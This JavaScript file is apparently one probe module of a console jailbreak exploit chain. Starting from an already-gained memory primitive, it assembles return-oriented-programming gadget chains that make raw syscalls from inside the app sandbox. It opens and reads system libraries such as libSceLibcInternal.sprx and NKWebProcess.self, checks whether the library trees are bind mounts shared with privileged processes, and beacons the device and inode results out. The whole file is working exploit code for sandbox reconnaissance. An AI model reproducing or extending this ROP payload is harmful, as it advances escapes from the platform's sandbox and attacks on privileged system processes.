// probe204 — vnode identity of the jail's system-library tree.
//
// <app>/common and <app>/common_ex are the system library trees (probe203).
// If common is a bind mount, st_dev(common) != st_dev(<app>) and the page
// cache is shared with the privileged consumers (VSH, NKWebProcess, ...).
// Also read the magic: 7f454c46 = plain ELF (mapped), SCE\0 = SELF wrapper.
//
//   round 0: randomized_path(0, pbuf, &len)   (len in/out, init 0x100)
//   round 1: <app>/common/lib/libSceLibcInternal.sprx  open/fstat/read/lseek
//   round 2: <app>/common_ex/lib/NKWebProcess.self     open/fstat/read
//   round 3: <app>/common  open(O_DIRECTORY)/fstat
//   round 4: <app>         open(O_DIRECTORY)/fstat
const p204_SYS_OPEN = 5;
const p204_SYS_CLOSE = 6;
const p204_SYS_READ = 3;
const p204_SYS_FSTAT = 0xbd;
const p204_SYS_LSEEK = 0x1de;
const p204_SYS_RANDOMIZED_PATH = 0x25a;
const p204_O_RDONLY = 0;
const p204_O_DIRECTORY = 0x20000;

globalThis.POC_ROUNDS = 5;
globalThis.POC_QUIET = false;

let p204_pbuf = 0;
let p204_lenptr = 0;
let p204_st1 = 0;
let p204_st2 = 0;
let p204_stc = 0;
let p204_sta = 0;
let p204_hdr1 = 0;
let p204_hdr2 = 0;
let p204_fd = 0;
let p204_size = 0;

function p204_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p204_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p204_qword(text, index) {
  let v = 0n;
  for (let j = 0; j < 8; j++) {
    const c = index + j < text.length ? text.charCodeAt(index + j) : 0;
    v |= BigInt(c) << BigInt(8 * j);
  }
  return v;
}

function p204_write_string_raw(T, addr, text) {
  const words = [];
  for (let i = 0; i < text.length; i += 8) {
    words.push(T.pop_rax, p204_qword(text, i), T.pop_rdi, addr + i, T.store_rax);
  }
  return { raw: words, tag: 'path' };
}

function p204_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p204_fd_call(T, rax, rest) {
  const raw = [T.pop_rdi, p204_fd, T.mov_rax_ptr_rdi, T.mov_rdi_rax, T.pop_rax, rax];
  for (const word of rest) raw.push(word);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p204_open(T, flags, tag) {
  const raw = p204_call(T, p204_SYS_OPEN, [p204_pbuf, flags]);
  raw.push(T.pop_rdi, p204_fd, T.store_rax);
  return { raw, tag };
}

function poc_prepare() {
  p204_pbuf = malloc(0x100);
  p204_lenptr = malloc(8);
  p204_st1 = malloc(0x100);
  p204_st2 = malloc(0x100);
  p204_stc = malloc(0x100);
  p204_sta = malloc(0x100);
  p204_hdr1 = malloc(0x40);
  p204_hdr2 = malloc(0x40);
  p204_fd = malloc(8);
  p204_size = malloc(8);
  for (let i = 0; i < 0x100; i++) write8(p204_pbuf + i, 0);
  write64(p204_lenptr, 0x100);
  for (const b of [p204_st1, p204_st2, p204_stc, p204_sta]) {
    for (let i = 0; i < 0x100; i++) write8(b + i, 0);
  }
  for (let i = 0; i < 0x40; i++) {
    write8(p204_hdr1 + i, 0);
    write8(p204_hdr2 + i, 0);
  }
  write64(p204_fd, 0);
  write64(p204_size, 0);

  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [
      { rax: p204_SYS_RANDOMIZED_PATH, address: T.syscall_wrapper, args: [0, p204_pbuf, p204_lenptr], tag: 'randomized_path' },
    ];
  }

  const len = p204_u32(p204_lenptr);
  const nul = len > 0 ? len - 1 : 10;

  if (round === 1) {
    return [
      p204_write_string_raw(T, p204_pbuf + nul, '/common/lib/libSceLibcInternal.sprx'),
      p204_open(T, p204_O_RDONLY, 'open_libc'),
      { raw: p204_fd_call(T, p204_SYS_FSTAT, [T.pop_rsi, p204_st1]), tag: 'fstat_libc' },
      { raw: p204_fd_call(T, p204_SYS_LSEEK, [T.pop_rsi, 0, T.pop_rdx, 2]), tag: 'lseek_libc' },
      { raw: [T.pop_rdi, p204_size, T.store_rax], tag: 'save_size' },
      { raw: p204_fd_call(T, p204_SYS_READ, [T.pop_rsi, p204_hdr1, T.pop_rdx, 0x40]), tag: 'read_libc' },
      { raw: p204_fd_call(T, p204_SYS_CLOSE, []), tag: 'close_libc' },
    ];
  }

  if (round === 2) {
    return [
      p204_write_string_raw(T, p204_pbuf + nul, '/common_ex/lib/NKWebProcess.self'),
      p204_open(T, p204_O_RDONLY, 'open_web'),
      { raw: p204_fd_call(T, p204_SYS_FSTAT, [T.pop_rsi, p204_st2]), tag: 'fstat_web' },
      { raw: p204_fd_call(T, p204_SYS_READ, [T.pop_rsi, p204_hdr2, T.pop_rdx, 0x40]), tag: 'read_web' },
      { raw: p204_fd_call(T, p204_SYS_CLOSE, []), tag: 'close_web' },
    ];
  }

  if (round === 3) {
    return [
      p204_write_string_raw(T, p204_pbuf + nul, '/common'),
      p204_open(T, p204_O_RDONLY | p204_O_DIRECTORY, 'open_common'),
      { raw: p204_fd_call(T, p204_SYS_FSTAT, [T.pop_rsi, p204_stc]), tag: 'fstat_common' },
      { raw: p204_fd_call(T, p204_SYS_CLOSE, []), tag: 'close_common' },
    ];
  }

  return [
    p204_write_string_raw(T, p204_pbuf + nul, '\0'),
    p204_open(T, p204_O_RDONLY | p204_O_DIRECTORY, 'open_app'),
    { raw: p204_fd_call(T, p204_SYS_FSTAT, [T.pop_rsi, p204_sta]), tag: 'fstat_app' },
    { raw: p204_fd_call(T, p204_SYS_CLOSE, []), tag: 'close_app' },
  ];
}

function p204_magic(hdr) {
  let s = '';
  for (let i = 0; i < 4; i++) s += ('00' + stage_view.getUint8(hdr - native_context.stage.backing + i).toString(16)).slice(-2);
  return s;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 5;
}

function poc_finish() {
  beacon(
    'P204',
    `len=${p204_u32(p204_lenptr)}|libc_dev=0x${p204_u64(p204_st1).toString(16)}|libc_ino=0x${p204_u64(p204_st1 + 8).toString(16)}|libc_size=0x${p204_u64(p204_size).toString(16)}|libc_magic=${p204_magic(p204_hdr1)}|web_dev=0x${p204_u64(p204_st2).toString(16)}|web_ino=0x${p204_u64(p204_st2 + 8).toString(16)}|web_magic=${p204_magic(p204_hdr2)}|common_dev=0x${p204_u64(p204_stc).toString(16)}|common_ino=0x${p204_u64(p204_stc + 8).toString(16)}|app_dev=0x${p204_u64(p204_sta).toString(16)}|app_ino=0x${p204_u64(p204_sta + 8).toString(16)}`,
  );
}
